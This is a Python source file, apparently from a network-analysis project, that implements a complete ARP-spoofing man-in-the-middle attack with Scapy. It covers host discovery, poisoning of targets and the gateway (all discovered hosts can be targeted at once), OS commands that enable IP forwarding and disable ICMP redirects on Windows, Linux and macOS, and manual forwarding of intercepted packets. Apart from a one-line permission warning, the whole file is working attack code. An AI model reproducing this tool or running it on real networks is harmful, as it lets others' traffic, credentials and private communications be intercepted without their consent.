"""
Man-in-the-Middle (MITM) module using ARP spoofing.
Similar to bettercap's ARP spoofing functionality.

⚠️ WARNING: Only use on networks you own or have explicit permission to test.
"""
import threading
import time
import subprocess
import platform
from typing import Optional, List, Dict
from dataclasses import dataclass, field
from datetime import datetime

from scapy.all import (
    ARP, Ether, srp, sendp, getmacbyip, conf, get_if_addr, get_if_hwaddr,
    sniff, IP
)


@dataclass
class NetworkHost:
    """Represents a discovered host on the network."""
    ip: str
    mac: str
    vendor: str = "Unknown"
    hostname: str = ""
    first_seen: datetime = field(default_factory=datetime.now)
    last_seen: datetime = field(default_factory=datetime.now)
    is_gateway: bool = False


class MITMController:
    """
    Controls ARP spoofing for Man-in-the-Middle attacks.
    
    How it works:
    1. Scan network to discover hosts
    2. Send fake ARP replies to target(s) saying "I am the gateway"
    3. Send fake ARP replies to gateway saying "I am the target(s)"
    4. Enable IP forwarding so traffic flows through us
    5. Sniffer captures all traffic passing through
    """
    
    def __init__(self):
        self._hosts: Dict[str, NetworkHost] = {}
        self._targets: List[str] = []  # IPs being spoofed
        self._gateway_ip: Optional[str] = None
        self._gateway_mac: Optional[str] = None
        self._our_ip: Optional[str] = None
        self._our_mac: Optional[str] = None
        self._interface: Optional[str] = None
        
        self._spoofing_active = False
        self._spoof_thread: Optional[threading.Thread] = None
        self._forward_thread: Optional[threading.Thread] = None
        self._stop_event = threading.Event()
        
        self._packets_intercepted = 0
        self._packets_forwarded = 0
        self._start_time: Optional[datetime] = None
        
    @property
    def is_active(self) -> bool:
        """Check if MITM is currently active."""
        return self._spoofing_active
    
    @property
    def targets(self) -> List[str]:
        """Get list of current target IPs."""
        return self._targets.copy()
    
    @property
    def hosts(self) -> List[dict]:
        """Get discovered hosts as list of dicts."""
        return [
            {
                "ip": h.ip,
                "mac": h.mac,
                "vendor": h.vendor,
                "hostname": h.hostname,
                "is_gateway": h.is_gateway,
                "first_seen": h.first_seen.isoformat(),
                "last_seen": h.last_seen.isoformat(),
            }
            for h in self._hosts.values()
        ]
    
    def get_status(self) -> dict:
        """Get current MITM status."""
        return {
            "is_active": self._spoofing_active,
            "interface": self._interface,
            "our_ip": self._our_ip,
            "our_mac": self._our_mac,
            "gateway_ip": self._gateway_ip,
            "gateway_mac": self._gateway_mac,
            "targets": self._targets,
            "hosts_discovered": len(self._hosts),
            "packets_intercepted": self._packets_intercepted,
            "uptime_seconds": (datetime.now() - self._start_time).total_seconds() if self._start_time else 0,
        }
    
    def set_interface(self, interface: str) -> bool:
        """Set the network interface to use."""
        try:
            # Ensure interface is always a string (convert if it's a Scapy object)
            if hasattr(interface, 'name'):
                self._interface = interface.name
            else:
                self._interface = str(interface) if interface else None
            
            self._our_ip = get_if_addr(interface)
            self._our_mac = get_if_hwaddr(interface)
            print(f"✅ Interface set: {self._interface}")
            print(f"   Our IP: {self._our_ip}")
            print(f"   Our MAC: {self._our_mac}")
            return True
        except Exception as e:
            print(f"❌ Error setting interface: {e}")
            return False
    
    def detect_gateway(self) -> Optional[str]:
        """Auto-detect the default gateway."""
        try:
            # Get default gateway from scapy
            gw = conf.route.route("0.0.0.0")[2]
            if gw and gw != "0.0.0.0":
                self._gateway_ip = gw
                self._gateway_mac = getmacbyip(gw)
                
                # Add gateway to hosts
                if self._gateway_ip and self._gateway_mac:
                    self._hosts[self._gateway_ip] = NetworkHost(
                        ip=self._gateway_ip,
                        mac=self._gateway_mac,
                        is_gateway=True
                    )
                
                print(f"✅ Gateway detected: {self._gateway_ip} ({self._gateway_mac})")
                return self._gateway_ip
        except Exception as e:
            print(f"❌ Error detecting gateway: {e}")
        return None
    
    def scan_network(self, ip_range: Optional[str] = None, timeout: int = 5) -> List[dict]:
        """
        Scan the network for hosts using ARP.
        
        Args:
            ip_range: IP range to scan (e.g., "192.168.1.0/24"). 
                     If None, auto-detect from interface.
            timeout: Scan timeout in seconds
            
        Returns:
            List of discovered hosts
        """
        if not self._our_ip:
            if not self._interface:
                # Try to use default interface
                default_iface = conf.iface
                # Convert to string if it's a Scapy object
                if hasattr(default_iface, 'name'):
                    self._interface = default_iface.name
                else:
                    self._interface = str(default_iface) if default_iface else None
            self.set_interface(self._interface)
        
        # Auto-detect IP range if not provided
        if not ip_range:
            # Assume /24 network
            ip_parts = self._our_ip.rsplit('.', 1)
            ip_range = f"{ip_parts[0]}.0/24"
        
        print(f"🔍 MITM Scanning network: {ip_range} (timeout={timeout}s, interface={self._interface})")
        
        try:
            # Create ARP request packet
            arp_request = ARP(pdst=ip_range)
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            packet = broadcast / arp_request
            
            # Send and receive with retry for better detection
            # Use same approach as main scanner - only pass iface if explicitly set
            kwargs = {"timeout": timeout, "verbose": False, "retry": 2}
            if self._interface:
                kwargs["iface"] = self._interface
            
            answered, _ = srp(packet, **kwargs)
            
            print(f"📡 Received {len(answered)} ARP responses")
            
            # Process responses
            for sent, received in answered:
                ip = received.psrc
                mac = received.hwsrc
                
                # Skip our own IP
                if ip == self._our_ip:
                    continue
                
                is_gateway = (ip == self._gateway_ip)
                
                if ip in self._hosts:
                    self._hosts[ip].last_seen = datetime.now()
                    self._hosts[ip].mac = mac  # Update MAC in case it changed
                else:
                    self._hosts[ip] = NetworkHost(
                        ip=ip,
                        mac=mac,
                        is_gateway=is_gateway,
                        vendor=self._lookup_vendor(mac)
                    )
            
            print(f"✅ Found {len(self._hosts)} hosts (including gateway)")
            return self.hosts
            
        except Exception as e:
            print(f"❌ Scan error: {e}")
            import traceback
            traceback.print_exc()
            return []
    
    def _lookup_vendor(self, mac: str) -> str:
        """Look up vendor from MAC address (first 3 octets)."""
        # Common vendor prefixes (OUI database subset)
        vendors = {
            # Virtual machines
            "00:50:56": "VMware",
            "00:0c:29": "VMware",
            "08:00:27": "VirtualBox",
            "52:54:00": "QEMU/KVM",
            # Raspberry Pi
            "b8:27:eb": "Raspberry Pi",
            "dc:a6:32": "Raspberry Pi",
            "e4:5f:01": "Raspberry Pi",
            # Apple
            "00:1a:79": "Apple",
            "f0:18:98": "Apple",
            "a4:83:e7": "Apple",
            "ac:de:48": "Apple",
            "14:7d:da": "Apple",
            "3c:06:30": "Apple",
            "a8:66:7f": "Apple",
            "bc:d0:74": "Apple",
            "f0:db:f8": "Apple",
            # Samsung
            "e0:22:a1": "Samsung",
            "00:21:19": "Samsung",
            "50:01:bb": "Samsung",
            "84:25:db": "Samsung",
            "a8:9f:ba": "Samsung",
            "cc:07:ab": "Samsung",
            "10:d5:42": "Samsung",
            "94:63:d1": "Samsung",
            # Xiaomi
            "ec:fa:bc": "Xiaomi",
            "64:cc:2e": "Xiaomi",
            "34:ce:00": "Xiaomi",
            "68:ab:bc": "Xiaomi",
            "78:11:dc": "Xiaomi",
            "f8:a4:5f": "Xiaomi",
            # Huawei
            "48:46:fb": "Huawei",
            "88:28:b3": "Huawei",
            "c8:d1:5e": "Huawei",
            "04:b0:e7": "Huawei",
            # TP-Link
            "18:d6:c7": "TP-Link",
            "50:c7:bf": "TP-Link",
            "b0:4e:26": "TP-Link",
            "ac:84:c6": "TP-Link",
            "30:b5:c2": "TP-Link",
            "c0:25:e9": "TP-Link",
            "54:c8:0f": "TP-Link",
            # D-Link
            "00:1e:58": "D-Link",
            "1c:7e:e5": "D-Link",
            "28:10:7b": "D-Link",
            # Philips
            "00:17:88": "Philips Hue",
            # Google
            "f4:f5:d8": "Google",
            "94:eb:2c": "Google",
            # Amazon
            "f0:27:2d": "Amazon",
            "74:c2:46": "Amazon",
            "a4:08:ea": "Amazon Echo",
            # Intel
            "00:1e:67": "Intel",
            "3c:97:0e": "Intel",
            "8c:8d:28": "Intel",
            # Realtek
            "00:e0:4c": "Realtek",
            "52:54:00": "Realtek",
            # Qualcomm
            "38:68:dd": "Qualcomm",
            # Brother printers
            "74:40:bb": "Brother",
            # HP
            "00:1e:0b": "HP",
            "3c:d9:2b": "HP",
            # Dell
            "d4:be:d9": "Dell",
            "18:a9:9b": "Dell",
            # Lenovo
            "28:d2:44": "Lenovo",
            "e8:40:f2": "Lenovo",
            # ASUS
            "00:1a:92": "ASUS",
            "2c:56:dc": "ASUS",
            "ac:9e:17": "ASUS",
            # Netgear
            "00:1f:33": "Netgear",
            "20:e5:2a": "Netgear",
            # Cisco/Linksys
            "00:1a:2b": "Cisco",
            "c8:d7:19": "Cisco",
            # LG
            "00:1e:75": "LG",
            "10:68:3f": "LG",
            # Sony
            "00:13:a9": "Sony",
            "fc:f1:52": "Sony PlayStation",
            # Microsoft/Xbox
            "28:18:78": "Microsoft",
            "7c:ed:8d": "Microsoft Xbox",
            # Nintendo
            "00:09:bf": "Nintendo",
            "00:1f:c5": "Nintendo",
            "e8:4e:ce": "Nintendo Switch",
            # Routers genéricos
            "44:48:b9": "Sagemcom (Router)",
            "d8:43:ae": "Humax",
            # Otros
            "90:31:4b": "Huawei",  # Posiblemente router o dispositivo Huawei
        }
        
        prefix = mac[:8].lower()
        return vendors.get(prefix, "Unknown")
    
    def add_target(self, ip: str) -> bool:
        """Add a target IP for MITM."""
        if ip == self._our_ip:
            print("❌ Cannot target ourselves!")
            return False
        if ip == self._gateway_ip:
            print("❌ Cannot target the gateway directly (it's always involved)")
            return False
        if ip in self._targets:
            print(f"⚠️ {ip} is already a target")
            return True
        
        # First check if we have this host in our discovered hosts cache
        if ip in self._hosts:
            mac = self._hosts[ip].mac
            print(f"✅ Found {ip} in cache with MAC {mac}")
        else:
            # Try to get MAC via ARP
            print(f"🔍 Looking up MAC for {ip}...")
            mac = getmacbyip(ip)
            if not mac:
                print(f"❌ Could not find MAC for {ip}. Try scanning the network first.")
                return False
        
        self._targets.append(ip)
        print(f"✅ Added target: {ip} ({mac})")
        return True
    
    def remove_target(self, ip: str) -> bool:
        """Remove a target from MITM."""
        if ip in self._targets:
            self._targets.remove(ip)
            print(f"✅ Removed target: {ip}")
            return True
        return False
    
    def add_all_targets(self) -> int:
        """Add all discovered hosts as targets (except gateway and us)."""
        count = 0
        for ip in self._hosts:
            if ip != self._our_ip and ip != self._gateway_ip:
                if self.add_target(ip):
                    count += 1
        return count
    
    def clear_targets(self):
        """Remove all targets."""
        self._targets.clear()
        print("✅ All targets cleared")
    
    def start(self) -> bool:
        """
        Start ARP spoofing attack.
        
        Returns:
            True if started successfully
        """
        if self._spoofing_active:
            print("⚠️ MITM already active")
            return False
        
        if not self._targets:
            print("❌ No targets selected. Use add_target() first.")
            return False
        
        if not self._gateway_ip or not self._gateway_mac:
            self.detect_gateway()
            if not self._gateway_ip:
                print("❌ Could not detect gateway")
                return False
        
        # Enable IP forwarding
        if not self._enable_ip_forwarding():
            print("❌ Could not enable IP forwarding")
            return False
        
        self._stop_event.clear()
        self._spoofing_active = True
        self._start_time = datetime.now()
        
        # Start spoofing thread
        self._spoof_thread = threading.Thread(
            target=self._spoof_loop,
            daemon=True,
            name="ARPSpoofer"
        )
        self._spoof_thread.start()
        
        # Start packet forwarding thread (Windows fix)
        self._forward_thread = threading.Thread(
            target=self._forward_loop,
            daemon=True,
            name="PacketForwarder"
        )
        self._forward_thread.start()
        
        print(f"🎯 MITM started!")
        print(f"   Gateway: {self._gateway_ip}")
        print(f"   Targets: {', '.join(self._targets)}")
        print(f"   📦 Packet forwarding: ACTIVO (Windows fix)")
        print(f"")
        print(f"   ⚠️  IMPORTANTE: Para ver el tráfico interceptado:")
        print(f"      1. Haz clic en 'Start Capture' en el frontend")
        print(f"      2. Usa la interfaz: {self._interface}")
        print(f"      3. El tráfico de {', '.join(self._targets)} aparecerá en la tabla")
        
        return True
    
    def stop(self) -> bool:
        """Stop ARP spoofing and restore ARP tables."""
        if not self._spoofing_active:
            return False
        
        print("🛑 Stopping MITM...")
        
        self._stop_event.set()
        self._spoofing_active = False
        
        if self._spoof_thread:
            self._spoof_thread.join(timeout=3)
        
        if self._forward_thread:
            self._forward_thread.join(timeout=3)
        
        # Restore ARP tables
        self._restore_arp_tables()
        
        # Disable IP forwarding
        self._disable_ip_forwarding()
        
        print(f"✅ MITM stopped, ARP tables restored")
        print(f"   Packets forwarded: {self._packets_forwarded}")
        return True
    
    def _spoof_loop(self):
        """Main ARP spoofing loop."""
        while not self._stop_event.is_set():
            try:
                for target_ip in self._targets:
                    target_mac = getmacbyip(target_ip)
                    if not target_mac:
                        continue
                    
                    # Tell target that we are the gateway
                    # ARP reply: "gateway_ip is at our_mac"
                    self._send_arp_spoof(target_ip, target_mac, self._gateway_ip)
                    
                    # Tell gateway that we are the target
                    # ARP reply: "target_ip is at our_mac"
                    self._send_arp_spoof(self._gateway_ip, self._gateway_mac, target_ip)
                    
                    self._packets_intercepted += 2
                
                # Send spoofed packets every 1-2 seconds to maintain poisoning
                time.sleep(1.5)
                
            except Exception as e:
                print(f"❌ Spoof error: {e}")
                time.sleep(1)
    
    def _send_arp_spoof(self, target_ip: str, target_mac: str, spoof_ip: str):
        """
        Send a spoofed ARP reply.
        
        This tells target_ip that spoof_ip is at our MAC address.
        """
        # Build complete packet with Ethernet layer
        # Ethernet layer specifies the destination MAC
        ether = Ether(dst=target_mac)
        
        # ARP layer with the spoofed information
        arp = ARP(
            op=2,           # ARP Reply (is-at)
            psrc=spoof_ip,  # "I am this IP" (the lie)
            hwsrc=self._our_mac,  # "My MAC is..." (our MAC)
            pdst=target_ip, # Sending to target
            hwdst=target_mac  # Target's real MAC
        )
        
        # Combine layers
        packet = ether / arp
        
        # Use sendp() for Layer 2 (Ethernet) packets
        sendp(packet, verbose=False, iface=self._interface)
    
    def _restore_arp_tables(self):
        """Restore original ARP tables by sending correct ARP info."""
        print("🔄 Restoring ARP tables...")
        
        for target_ip in self._targets:
            target_mac = getmacbyip(target_ip)
            if not target_mac:
                continue
            
            # Send correct ARP to target (gateway's real MAC)
            packet1 = Ether(dst=target_mac) / ARP(
                op=2,
                psrc=self._gateway_ip,
                hwsrc=self._gateway_mac,
                pdst=target_ip,
                hwdst=target_mac
            )
            
            # Send correct ARP to gateway (target's real MAC)
            packet2 = Ether(dst=self._gateway_mac) / ARP(
                op=2,
                psrc=target_ip,
                hwsrc=target_mac,
                pdst=self._gateway_ip,
                hwdst=self._gateway_mac
            )
            
            # Send multiple times to ensure restoration
            for _ in range(3):
                sendp(packet1, verbose=False, iface=self._interface)
                sendp(packet2, verbose=False, iface=self._interface)
                time.sleep(0.3)
    
    def _enable_ip_forwarding(self) -> bool:
        """Enable IP forwarding on the system."""
        try:
            system = platform.system().lower()
            
            if system == "windows":
                print("⚠️ Configuring Windows for packet forwarding...")
                
                # Method 1: Enable via registry
                try:
                    subprocess.run([
                        "reg", "add",
                        "HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters",
                        "/v", "IPEnableRouter",
                        "/t", "REG_DWORD",
                        "/d", "1",
                        "/f"
                    ], capture_output=True, check=True)
                    print("   ✅ IP forwarding enabled in registry")
                except Exception as e:
                    print(f"   ⚠️ Registry update failed: {e}")
                
                # Method 2: Enable via PowerShell
                try:
                    result = subprocess.run([
                        "powershell", "-Command",
                        "Set-NetIPInterface -Forwarding Enabled -ErrorAction SilentlyContinue"
                    ], capture_output=True, text=True)
                    print("   ✅ IP forwarding enabled via PowerShell")
                except Exception as e:
                    print(f"   ⚠️ PowerShell method error: {e}")
                
                # Method 3: Disable ICMP Redirects (critical for MITM)
                try:
                    subprocess.run([
                        "netsh", "interface", "ipv4", "set", "global",
                        "icmpredirects=disabled"
                    ], capture_output=True, check=True)
                    print("   ✅ ICMP Redirects disabled")
                except Exception as e:
                    print(f"   ⚠️ Could not disable ICMP redirects: {e}")
                
                # Method 4: Configure the specific interface
                if self._interface:
                    try:
                        subprocess.run([
                            "netsh", "interface", "ipv4", "set", "interface",
                            self._interface, "forwarding=enabled"
                        ], capture_output=True)
                        print(f"   ✅ Forwarding enabled on {self._interface}")
                    except:
                        pass
                
                print("")
                print("   ⚠️ IMPORTANTE: Si el dispositivo pierde conexión:")
                print("      1. Ejecuta PowerShell como Administrador")
                print("      2. Ejecuta: netsh interface ipv4 set global icmpredirects=disabled")
                print("      3. Ejecuta: Set-NetIPInterface -Forwarding Enabled")
                print("      4. Reinicia el MITM")
                
            elif system == "linux":
                with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                    f.write("1")
                # Disable ICMP redirects on Linux
                subprocess.run(["sysctl", "-w", "net.ipv4.conf.all.send_redirects=0"], 
                             capture_output=True)
                subprocess.run(["sysctl", "-w", "net.ipv4.conf.all.accept_redirects=0"], 
                             capture_output=True)
                print("✅ IP forwarding enabled, ICMP redirects disabled")
                
            elif system == "darwin":  # macOS
                subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=1"], 
                             capture_output=True, check=True)
                print("✅ IP forwarding enabled")
            
            return True
            
        except Exception as e:
            print(f"⚠️ Could not enable IP forwarding: {e}")
            print("   You may need to enable it manually or run as administrator")
            return True  # Continue anyway, user might have already enabled it
    
    def _disable_ip_forwarding(self) -> bool:
        """Disable IP forwarding on the system."""
        try:
            system = platform.system().lower()
            
            if system == "windows":
                subprocess.run([
                    "reg", "add",
                    "HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters",
                    "/v", "IPEnableRouter",
                    "/t", "REG_DWORD",
                    "/d", "0",
                    "/f"
                ], capture_output=True)
                
            elif system == "linux":
                with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
                    f.write("0")
                    
            elif system == "darwin":
                subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=0"],
                             capture_output=True)
            
            return True
        except:
            return False
    
    def _forward_loop(self):
        """
        Manual packet forwarding loop.
        Captures packets destined to our MAC and forwards them to the correct destination.
        This is necessary on Windows where IP forwarding doesn't work reliably for MITM.
        """
        print("📦 Starting packet forwarder...")
        
        def forward_packet(packet):
            """Forward a single packet if it's for one of our targets."""
            try:
                # Only process IP packets
                if not packet.haslayer(IP):
                    return
                
                # Only process packets with Ethernet layer
                if not packet.haslayer(Ether):
                    return
                
                eth = packet[Ether]
                ip = packet[IP]
                
                # Ignore packets from/to ourselves
                if ip.src == self._our_ip or ip.dst == self._our_ip:
                    return
                
                # Check if packet is for a target (going to gateway)
                if ip.src in self._targets and eth.dst == self._our_mac:
                    # Packet from target to gateway - forward to gateway
                    packet[Ether].src = self._our_mac
                    packet[Ether].dst = self._gateway_mac
                    sendp(packet, verbose=False, iface=self._interface)
                    self._packets_forwarded += 1
                    
                # Check if packet is from gateway to target
                elif ip.dst in self._targets and eth.dst == self._our_mac:
                    # Packet from gateway to target - forward to target
                    target_mac = getmacbyip(ip.dst)
                    if target_mac:
                        packet[Ether].src = self._our_mac
                        packet[Ether].dst = target_mac
                        sendp(packet, verbose=False, iface=self._interface)
                        self._packets_forwarded += 1
                        
            except Exception as e:
                # Silently ignore errors to avoid spam
                pass
        
        try:
            # Sniff packets destined to our MAC address
            sniff(
                iface=self._interface,
                prn=forward_packet,
                store=False,
                stop_filter=lambda x: self._stop_event.is_set(),
                filter=f"ether dst {self._our_mac}"  # Only packets for us
            )
        except Exception as e:
            print(f"⚠️ Packet forwarder error: {e}")


# Singleton instance
mitm_controller = MITMController()
